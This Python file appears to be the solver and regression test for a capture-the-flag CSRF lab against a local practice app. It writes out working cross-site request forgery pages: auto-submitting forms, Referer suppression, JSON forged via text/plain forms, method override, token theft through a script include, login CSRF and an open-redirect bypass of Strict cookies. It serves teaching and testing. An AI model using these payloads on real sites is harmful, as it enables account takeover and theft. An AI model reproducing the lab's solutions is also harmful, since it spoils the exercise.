#!/usr/bin/env python3
"""Solves every challenge of the CSRF lab the intended way, over HTTP only.

    python3 labs/csrf/tests/solve.py                 # all eleven
    python3 labs/csrf/tests/solve.py owner settle    # only these

Every attack is a page stored on the exploit server and one visit by a signed-in victim. It is
the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import html
import os
import re
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "csrf"
APP = os.environ.get("CSRF_APP_URL", "http://127.0.0.1:8130")
EXPLOIT = os.environ.get("CSRF_EXPLOIT_URL", "http://localhost:8131")
URLS = [APP, EXPLOIT]
PASSWORD = "correct-horse-battery"


def need(condition, message):
    if not condition:
        raise AssertionError(message)


class Attacker:
    """Our own Tenner account plus the exploit server."""

    def __init__(self):
        self.server = Client(EXPLOIT)
        self.json = {"Accept": "application/json"}
        self.web = Client(APP)
        self.name = "solver%d" % (time.time() * 1000 % 10 ** 9)
        self.web.post("/account/register", {"username": self.name, "password": PASSWORD, "display": "Solver"})
        need("Hello, Solver" in self.web.get("/").text, "sign-up failed")
        self.pages = 0

    def attack(self, victim, body, headers="Content-Type: text/html; charset=utf-8"):
        """Stores `body` as a new page and sends `victim` to it."""
        self.pages += 1
        path = "/p%d" % self.pages
        reply = self.server.post("/_/save", {"path": path, "body": body, "headers": headers}, headers=self.json).json()
        need(reply.get("ok"), "exploit server refused the page: %s" % reply)
        reply = self.server.post("/_/deliver", {"victim": victim, "path": path}, headers=self.json).json()
        need(reply.get("ok"), "could not send %s: %s" % (victim, reply))

    def hits(self):
        return self.server.get("/_/state.json").json()["hits"]

    def token(self):
        found = re.search(r'"csrf":"([0-9a-f]{32})"', self.web.get("/account/session.js").text)
        need(found, "no token in session.js")
        return found.group(1)


def until(check, what, seconds=40):
    """Polls `check` until it returns something truthy: the victim needs a few seconds."""
    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        result = check()
        if result:
            return result
        time.sleep(0.7)
    raise AssertionError("%s: nothing changed, the forged request did not go through" % what)


def auto_form(action, fields, extra=""):
    inputs = "".join('<input type="hidden" name="%s" value="%s">' % (html.escape(k), html.escape(v)) for k, v in fields.items())
    return '<!doctype html>%s<form id="f" method="post" action="%s%s">%s</form><script>document.getElementById("f").submit()</script>' % (
        extra, APP, action, inputs)


def note_of(username, password):
    """Sign in as somebody and read the private note on their account page."""
    def attempt():
        web = Client(APP)
        web.post("/account/login", {"username": username, "password": password})
        page = web.get("/account")
        return page.flag() if "Private note" in page.text else None
    return attempt


# 1 ---------------------------------------------------------------------------------------
def password(me):
    """The old settings page changes the password with one POST and asks for nothing else."""
    need('name="csrf"' not in me.web.get("/legacy/settings").text, "the old page should have no token")
    me.attack("noor", auto_form("/legacy/settings/password", {"password": "noor-" + PASSWORD}))
    return until(note_of("noor", "noor-" + PASSWORD), "password")


# 2 ---------------------------------------------------------------------------------------
def contact(me):
    """Adding a trusted contact is a link. Links can be followed for you."""
    need(me.web.get("/statement/ravi").status == 403, "Ravi's statement should be closed to strangers")
    me.attack("ravi", '<!doctype html><script>location = "%s/contacts/add?user=%s"</script>' % (APP, me.name))
    return until(lambda: me.web.get("/statement/ravi").flag(), "contact")


# 3 ---------------------------------------------------------------------------------------
def webhook(me):
    """The token is checked when it is sent. So do not send it."""
    wrong = me.web.post("/account/webhook", {"url": EXPLOIT + "/x/mine", "csrf": "0" * 32})
    need(wrong.status == 403, "a wrong token should be refused")
    missing = me.web.post("/account/webhook", {"url": EXPLOIT + "/x/mine"})
    need("Webhook saved" in missing.url.replace("%20", " "), "a missing token should be accepted")
    me.attack("imogen", auto_form("/account/webhook", {"url": EXPLOIT + "/x/imogen"}))

    def arrived():
        for hit in me.hits():
            if hit["uri"] == "/x/imogen" and hit["method"] == "POST":
                found = FLAG_RE.search(hit["body"])
                return found.group(0) if found else None
    return until(arrived, "webhook")


# 4 ---------------------------------------------------------------------------------------
def house_join(me):
    """The token only has to be a real one. Ours is real."""
    page = me.web.get("/house/1")
    need("Key safe code" not in page.text, "the key safe code should be for housemates only")
    form_token = re.search(r'name="csrf" value="([0-9a-f]{32})"', page.text).group(1)
    waiting = me.web.post("/house/1/join", {"csrf": form_token})
    request = re.search(r"Your request <code>#(\d+)</code>", me.web.get("/house/1").text)
    need(request, "the join request is not shown")
    me.attack("greta", auto_form("/house/1/requests/%s/approve" % request.group(1), {"csrf": me.token()}))

    def inside():
        text = me.web.get("/house/1").text
        return FLAG_RE.search(text).group(0) if "Key safe code" in text and FLAG_RE.search(text) else None
    return until(inside, "house-join")


# 5 ---------------------------------------------------------------------------------------
def owner(me):
    """The Referer is checked when there is one. A page can ask the browser not to send it."""
    page = auto_form("/house/2/owner", {"member": me.name}, extra='<meta name="referrer" content="no-referrer">')
    me.attack("bruno", page)

    def handed_over():
        text = me.web.get("/house/2").text
        return FLAG_RE.search(text).group(0) if "Deposit reference" in text and FLAG_RE.search(text) else None
    return until(handed_over, "owner")


# 6 ---------------------------------------------------------------------------------------
def settle(me):
    """A Lax cookie does not travel with a cross-site POST. It does with a link, and Tenner Pay
    lets a GET say that it is really a POST."""
    link = "%s/pay/send?_method=POST&to=%s&amount=5" % (APP, me.name)
    me.attack("dara", '<!doctype html><script>location = "%s"</script>' % link)
    return until(lambda: me.web.get("/pay").flag(), "settle")


# 7 ---------------------------------------------------------------------------------------
def statement(me):
    """The Referer has to contain the site's address. Nothing says where."""
    page = ('<!doctype html><form id="f" method="post" action="%s/statement/send">'
            '<input type="hidden" name="to" value="%s"></form>'
            '<script>history.pushState("", "", "/?%s"); document.getElementById("f").submit()</script>'
            % (APP, me.name, APP.split("//")[1]))
    me.attack("lena", page, headers="Content-Type: text/html; charset=utf-8\nReferrer-Policy: unsafe-url")
    return until(lambda: me.web.get("/inbox").flag(), "statement")


# 8 ---------------------------------------------------------------------------------------
def json_api(me):
    """The API wants JSON and never looks at the Content-Type. A text/plain form can write JSON."""
    need(me.web.get("/statement/tomas").status == 403, "Tomas's statement should be closed to strangers")
    page = ('<!doctype html><form id="f" method="post" enctype="text/plain" action="%s/api/v1/contacts">'
            '<input type="hidden" name=\'{"user":"%s","pad":"\' value=\'"}\'></form>'
            '<script>document.getElementById("f").submit()</script>' % (APP, me.name))
    me.attack("tomas", page)
    return until(lambda: me.web.get("/statement/tomas").flag(), "json")


# 9 ---------------------------------------------------------------------------------------
def login(me):
    """The login form has no token either. Sign Felix in to OUR account and let him fill it in."""
    me.attack("felix", auto_form("/account/login", {"username": me.name, "password": PASSWORD}))

    def typed():
        found = re.search(r'id="payout-iban" name="iban" value="([^"]*)"', me.web.get("/account").text)
        flag = FLAG_RE.search(found.group(1)) if found else None
        return flag.group(0) if flag else None
    return until(typed, "login")


# 10 --------------------------------------------------------------------------------------
def token_leak(me):
    """A proper token, tied to the session. But it is handed out by a script, and any page can
    include a script from another site and read the variables it sets."""
    need(me.web.post("/account/security/password", {"password": "x" * 8, "csrf": "0" * 32}).status == 403,
         "the new password form should insist on the right token")
    page = ('<!doctype html><script src="%s/account/session.js"></script>'
            '<form id="f" method="post" action="%s/account/security/password">'
            '<input type="hidden" name="csrf" id="t"><input type="hidden" name="password" value="%s"></form>'
            '<script>document.getElementById("t").value = window.TENNER.csrf; document.getElementById("f").submit()</script>'
            % (APP, APP, "signe-" + PASSWORD))
    me.attack("signe", page)
    return until(note_of("signe", "signe-" + PASSWORD), "token-leak")


# 11 --------------------------------------------------------------------------------------
def staff(me):
    """A Strict cookie never travels with a request that starts on another site. So make the
    site send the request itself: its own "done" page navigates wherever ?back= says."""
    need("Operators only" in me.web.get("/admin").text, "the console should be closed to members")
    need("/admin/members/role?member=" in Client(APP).get("/assets/admin.js").text, "admin.js should show the role link")
    back = "/admin/members/role?member=%s&role=staff" % me.name
    me.attack("odile", '<!doctype html><script>location = "%s/done?back=" + encodeURIComponent("%s")</script>' % (APP, back))

    def promoted():
        text = me.web.get("/admin").text
        return FLAG_RE.search(text).group(0) if "Operator key" in text else None
    return until(promoted, "staff")


CHALLENGES = [
    ("password", password), ("contact", contact), ("webhook", webhook), ("house-join", house_join),
    ("owner", owner), ("settle", settle), ("statement", statement), ("json", json_api),
    ("login", login), ("token-leak", token_leak), ("staff", staff),
]


# What must NOT work: a victim can only be reached through their own challenge.
def isolation(me):
    problems = []
    me.attack("greta", auto_form("/legacy/settings/password", {"password": "greta-" + PASSWORD}))
    me.attack("lena", '<!doctype html><script>location = "%s/contacts/add?user=%s"</script>' % (APP, me.name))
    time.sleep(12)
    probe = Client(APP)
    probe.post("/account/login", {"username": "greta", "password": "greta-" + PASSWORD})
    if "Private note" in probe.get("/account").text:
        problems.append("Greta's password can be changed through the old settings page")
    if me.web.get("/statement/lena").status != 403:
        problems.append("Lena can be made to add a trusted contact")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    me = Attacker()
    me.server.post("/_/clear", headers=me.json)
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver(me)
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation(me)
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
